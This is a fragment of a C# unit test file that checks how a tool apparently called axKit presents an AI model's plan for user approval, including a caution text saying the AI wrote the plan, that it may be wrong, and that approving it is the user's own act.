    /// <summary>The answer that opens the whole plan answers nothing; its text begins with the plan's caution, then the plan as a reader reads it. Escape refuses.</summary>
    [Fact]
    public void Reading_the_whole_plan_answers_nothing_and_begins_with_the_caution()
    {
        var asking = Asking("plan");
        Assert.True(asking.Explains(StreamAsking.PlanReadKey));
        Assert.False(asking.Explains(StreamAsking.ExplainKey));
        Assert.Null(asking.Answer(StreamAsking.PlanReadKey));
        Assert.Equal("Claude's plan", asking.ExplainTitle);
        Assert.StartsWith(AiCaution.Plan("Claude") + "\n\nPlan: create plan-probe.txt", asking.ExplainText);
        Assert.Contains("2. Confirm the file exists and contains hi, then reply with exactly: carried out.", asking.ExplainText);

        Assert.Equal("deny", Json(asking.Escape()!).GetProperty("behavior").GetString());
    }

    /// <summary>The plan's caution says who wrote it, that it can be wrong, that nothing is checked, what approving lets happen, and whose act it is (rule 11).</summary>
    [Fact]
    public void The_plans_caution_says_who_wrote_it_and_whose_act_approving_is()
    {
        var caution = AiCaution.Plan("Claude");
        Assert.Contains("an AI model, wrote this plan", caution);
        Assert.Contains("It can be wrong", caution);
        Assert.Contains("axKit has checked none of it", caution);
        Assert.Contains("auto mode", caution);
        Assert.Contains("your own act", caution);
        Assert.Contains("Approving lets Claude carry it out", AiCaution.PlanAsked("Claude"));
    }
}
